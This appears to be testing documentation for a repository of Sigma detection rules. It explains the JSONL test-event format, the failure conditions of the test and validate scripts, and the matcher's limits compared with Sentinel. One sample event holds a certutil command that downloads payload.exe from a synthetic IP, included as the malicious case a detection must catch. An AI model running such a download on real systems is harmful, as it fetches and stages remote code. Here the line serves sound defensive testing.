# Tests

Every detection has a log file with the same name under `tests/`:
`detections/windows/proc_creation_certutil_download.yml` is tested by
`tests/windows/proc_creation_certutil_download.jsonl`.

Each line is one event using Sigma field names, which for process creation are
the Sysmon Event ID 1 names (`Image`, `CommandLine`, `ParentImage`):

```json
{"_expect": "match", "Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil.exe -urlcache -split -f http://198.51.100.23/payload.exe C:\\Users\\Public\\p.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe"}
{"_expect": "no_match", "Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil.exe -hashfile C:\\Temp\\setup.msi SHA256", "ParentImage": "C:\\Windows\\explorer.exe"}
```

- `"_expect": "match"` is malicious activity the detection must catch.
- `"_expect": "no_match"` is a benign look-alike it must ignore, usually the
  same binary with normal arguments.

## What fails

`python bin/test.py` fails if a detection has no log file, if a log lacks
either kind of event, if a `match` event is missed, or if a `no_match` event
fires.

`python bin/validate.py` fails if a test event contains a field that is not in
the log source specification. This matters for `no_match` events: with a
misspelled field name the event would pass for the wrong reason.

All hosts, users, IP addresses and domains in the logs are synthetic.

## What the tests do not prove

The tests evaluate the Sigma logic with a small matcher in `bin/test.py`. It
supports the modifiers `contains`, `startswith`, `endswith` and `all`, and the
condition keywords `and`, `or`, `not`, `1 of` and `all of`; a detection using
anything else fails with a clear message.

They do not run the converted KQL in Sentinel, so a field-mapping problem in a
real workspace is not caught here. The optional live check
(`bin/simulate_volume.py`, see the README) covers that.
